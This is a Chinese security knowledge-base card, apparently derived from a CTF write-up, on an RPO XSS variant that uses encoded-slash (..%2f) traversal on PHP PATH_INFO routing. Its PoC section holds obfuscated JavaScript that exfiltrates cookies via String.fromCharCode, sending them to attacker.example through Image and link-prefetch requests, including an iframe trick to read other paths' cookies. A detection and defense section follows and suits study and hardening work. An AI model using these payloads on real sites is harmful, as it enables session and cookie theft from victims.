---
id: web-generic-xss-rpo-encoded-slash-traversal-relative-script
title: RPO 编码斜杠穿越变体：主文档 URL 用 ..%2f.. 让服务端解码后回溯到含相对 script 的模板页，浏览器不解码 %2f 使相对脚本请求仍路由到攻击者可控纯文本内容并当 JS 执行
type: scenario
domain: web
path: web/generic/xss
technique: rpo-encoded-slash-traversal-relative-script-content
tags:
- web
- xss
- rpo
- relative-path-overwrite
- path-traversal
- url-encoding
- php
- path-info
- url-rewrite
- content-type
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1469
  verified_at: '2026-12-21T10:40:32+08:00'
  notes: 已对照原文与 13 张截图核对；PHPINFO URL 模式、..%2f..%2f 穿越（服务端解码 %2f 归一化到 /index.php 模板、浏览器不解码 %2f 使相对脚本请求落回 view/article/<id> 返回可控纯文本当 JS）、标题空与非空对照、fromCharCode 外带与 iframe 读 cookie + prefetch 外带均与原文一致；卡内已匿名化（赛事名、作者名、原题域名与 flag 目录未入卡，charCode 码点已按占位域名重算）；原文无受影响版本；dedup 复核与基础 RPO 卡为编码斜杠穿越变体，非同链重复
url: /docs/web/generic/xss/web-generic-xss-rpo-encoded-slash-traversal-relative-script/
draft: false
kb_aliases:
- RPO 编码斜杠穿越
- '%2f 目录穿越 RPO'
- 编码斜杠相对路径覆盖
- phpinfo URL 模式 RPO
- ..%2f..%2findex.php RPO XSS
- RPO 服务端解码客户端不解码
- relative path overwrite encoded slash
---

## 一句话结论

在 PHPINFO URL 风格（PATH_INFO 路由：`/index.php/<键>/<值>/…`）的站点上，把主文档 URL 写成 `/index.php/view/article/<id>/..%2f..%2f..%2f..%2findex.php`：服务端把 `%2f` 解码成 `/` 并归一化 `..`，回溯到 `/index.php` 返回含相对 `<script src="static/js/jquery.min.js">` 的模板页；浏览器不解码 `%2f`、也不折叠这段「伪目录」，页面里的相对脚本请求因此仍落在 `view/article/<id>` 这条路由上——服务器把攻击者可控的文章内容（标题留空时的纯文本 `alert(1)`）当 JS 文件返回，被 `<script>` 当场执行，形成 XSS。

## 原理

- PHPINFO URL 模式（背景）：`/index.php/view/article/763` 等价于 `/index.php?mod=view&article=763`——入口脚本之后按 `/键/值/键/值` 解析 PATH_INFO；路由器遇到无法识别的段就停下，返回前面能识别的页面。
- 服务端视角：Apache/Nginx + PHP 先对请求路径做 `%2f` → `/` 解码，再按目录规则归一化 `..`。`/index.php/view/article/36967/../../../../index.php` 归一化后就是 `/index.php`，返回首页模板——模板里用相对路径引用了 `static/js/jquery.min.js`（同页还有根相对的 `/static/js/bootstrap.min.js`，不参与解析差异）。
- 浏览器视角：浏览器不会把 `%2f` 当路径分隔符，`..%2f..%2f..%2f..%2findex.php` 只是文章 36967 后面的一段「普通数据」；相对引用 `static/js/jquery.min.js` 仍以 `/index.php/view/article/36967/` 为基准解析。原文对请求的描述是变成 `…/36967/..%2f..%2f..%2f..%2findex.php/static/js/jquery.min.js`（若按 RFC 3986 去掉最后一段则是 `…/36967/static/js/jquery.min.js`）——两条路径在服务端路由上的前缀都仍是 `view/article/36967`，效果一致。
- 服务端再解析该相对请求：PATH_INFO 还是 `view/article/36967/…`，路由器读到 `..%2f…` 这类不认识的段就停，回退到 article=36967 的查看页——也就是攻击者可控的内容。
- 为什么能当 JS：当这条记录「标题为空」时，查看页只输出纯文本内容、没有 HTML 包裹；正文写 `alert(1)` 时这份响应就是合法的 JS。响应没有 `X-Content-Type-Options: nosniff` 时，旧 WebKit/PhantomJS 等会对 `text/html` 的 script 响应照常按 JS 解析执行（原文 XSS bot 为 PhantomJS 2.1.1），`<script src>` 于是执行了攻击者内容（原文弹窗 alert(1)）。若标题非空，响应带 `<h1>标题</h1>` 之类的 HTML，作为 JS 解析会报语法错误——原文用两种标题状态做了对照。
- 与普通 RPO 的差别：普通 RPO 只是把 `/入口/任意后缀` 当目录，相对资源重新命中同一入口、把整页 HTML 当 JS 解析；本变体多了「服务端解码 `%2f` 并沿 `..` 换页、浏览器不换目录」这一层，主文档来自模板页而相对脚本响应来自另一个可控内容端点，不需要把整页 HTML 拼成合法 JS。
- 根因：同一 URL 在服务端与浏览器两套「解码 + 点段归一化」规则下被理解成不同资源——服务端看到的是回溯后的 `/index.php`，浏览器看到的是文章路径下带 `%2f` 的假目录。

## 触发条件

- 路由为 PHP PATH_INFO/URL 重写风格，且对多余路径段「遇到无法识别的段就回退返回前面能识别的页面」（phpinfo URL 模式）。
- 服务器对 URL 路径做 `%2f`→`/` 解码与 `..` 归一化（Apache/Nginx 默认行为）。
- 页面模板使用相对路径引用脚本（`src="static/js/jquery.min.js"`），且该模板能由 `..` 回溯到的入口命中。
- 存在「URL 中含可控 id、输出可控纯文本且无 HTML 包裹」的页面，其路径前缀能与主文档 URL 的目录对齐。
- 响应无 `X-Content-Type-Options: nosniff`，浏览器愿意把 `text/html` 响应当 JS 执行。
- 能诱导受害者或 XSS bot 访问构造出来的 URL。

## 利用步骤

1. 确认 phpinfo URL 模式：访问 `/index.php/view/article/<id>`，与 `/index.php?mod=view&article=<id>` 对比内容是否一致。
2. 建可控内容：新建一条标题留空、正文为 `alert(1)` 的记录，确认 `/index.php/view/article/<id>/` 返回的就是裸的 `alert(1)`（无 HTML 头尾）。
3. 验证穿越：访问 `/index.php/view/article/<id>/..%2f..%2f..%2f..%2findex.php`，应看到返回的是首页模板（含相对 `<script src="static/js/jquery.min.js">`）。
4. 观察相对请求：在 Network 面板看 `static/js/jquery.min.js` 的请求地址落到 `view/article/<id>/…` 下，响应体是第 2 步的纯文本，被当 JS 执行（原文弹窗 alert(1)）。
5. 换实际载荷：正文换成外带代码；若过滤引号，用 `String.fromCharCode(...)` 构造字符串（见 PoC）。
6. 让 bot/受害者打开构造好的 URL；外带请求的 Referer 就是这条 RPO URL，可用来确认（原文 nc 收到 `GET /<cookie>`）。
7. 需要读其它路径下的 cookie 时，用同源 iframe 指向该路径、onload 后读 `contentWindow.document.cookie`，再用 `<link rel=prefetch href=…>` 外带（同样可用 fromCharCode 避开引号过滤）。

## PoC

```text
# 1) 可控内容：标题留空，正文即 JS 文本
Title:  (留空)
Content: alert(1)

# 2) 主文档 URL（%2f 编码斜杠 + .. 穿越）
http://target:20000/index.php/view/article/36967/..%2f..%2f..%2f..%2findex.php
# 服务端解码并归一化后 <=> /index.php（首页模板，含相对脚本）

# 3) 页面里的相对脚本请求（浏览器不解码 %2f）
.../index.php/view/article/36967/..%2f..%2f..%2f..%2findex.php/static/js/jquery.min.js
# 或按 RFC 去掉最后一段：.../index.php/view/article/36967/static/js/jquery.min.js
# 路由器回退到 article=36967 查看页 -> 返回 alert(1) -> 当 JS 执行

# 4) 对照：标题非空
Title: test
Content: alert(1)
# 返回 <h1>test</h1> + alert(1)，当 JS 解析报语法错误
```

```js
// 引号被过滤：URL 前缀用 fromCharCode 拼（码点对应 http://attacker.example:233/）
(new Image()).src = String.fromCharCode(104,116,116,112,58,47,47,97,116,116,97,99,107,101,114,46,101,120,97,109,112,108,101,58,50,51,51,47)+document.cookie;
```

```js
// 同源 iframe 读另一目录的 cookie，再用 <link rel=prefetch> 外带（字符串全用 fromCharCode）
var iframe = document.createElement(String.fromCharCode(105,102,114,97,109,101));
iframe.src = String.fromCharCode(47,115,101,99,114,101,116,47);          // "/secret/"
iframe.id = String.fromCharCode(102,114,97,109,101);                      // "frame"
document.body.appendChild(iframe);
iframe.onload = function () {
  var c = document.getElementById(String.fromCharCode(102,114,97,109,101)).contentWindow.document.cookie;
  var n0t = document.createElement(String.fromCharCode(108,105,110,107));
  n0t.setAttribute(String.fromCharCode(114,101,108), String.fromCharCode(112,114,101,102,101,116,99,104)); // rel=prefetch
  n0t.setAttribute(String.fromCharCode(104,114,101,102), String.fromCharCode(47,47,97,116,116,97,99,107,101,114,46,101,120,97,109,112,108,101,47,63,102,108,97,103,61) + c); // href="//attacker.example/?flag="
  document.head.appendChild(n0t);
};
```

## 变体与关联

- 基础 RPO 卡：[[web-generic-xss-rpo-relative-path-overwrite]]（`/入口/任意后缀`，相对资源重命中同一入口、整页 HTML 当 JS 解析）。本卡是「`%2f` 编码 + `..` 穿越」变体：主文档来自模板页、脚本响应来自可控内容页。
- 其它编码/归一化差异变体：[[ctf-web-relative-script-path-override-open-redirect-firefox-encoded-dot]]（Firefox 末尾 `.%2E` 不折叠 + `//host` 开放重定向）；[[ctf-web-rpo-request-uri-html-comment-balance-localhost-bot-secret-exfil]]（整页 HTML 当 JS 的注释配平）。
- CSS 方向：[[web-generic-csrf-rpo-css-selector-side-channel]]、[[web-generic-xs-leaks-swagger-ui-rpo-css-injection-csrf-token]]。
- 引号过滤下的 fromCharCode 构造：[[web-generic-xss-encoding-bypass-entity-unicode-hex-octal-base64]]、[[web-generic-xss-script-context-fromcharcode-concat-document-write]]、[[web-generic-xss-admin-review-img-attr-breakout-charcode]]。
- 同源 iframe 读其它路径数据 + Image/prefetch 外带的 admin-bot 利用：[[web-generic-xss-csrf-token-error-reflection-admin-bot-same-origin-token-extract]]。

## 检测与防御

- 检测：访问日志出现 `%2f`/`%2F` 与 `..` 组合的路径、入口脚本后跟多层 `../` 的 URL；同一会话里主文档请求与相对脚本请求的 PATH_INFO 指向不同页面；`<script src>` 请求响应 `Content-Type: text/html` 却返回 200 正常内容。
- 修复（路由）：对 PATH_INFO 先规范化再路由；出现 `..`、编码斜杠等异常段直接 400，不做「无法识别就回退」的宽松解析。
- 修复（输出）：模板资源引用改绝对路径或用 `<base>` 固定基址；HTML 响应加 `X-Content-Type-Options: nosniff` 与正确 Content-Type；可控内容页以 `text/plain` 输出，不要以 `text/html` 回显纯文本。
- 修复（Web 服务器）：拒绝解码后含路径穿越的请求（规范化 `%2f` 后再判 `..`、开启严格路径合并），或前置 WAF 规则拦 `%2f..`。
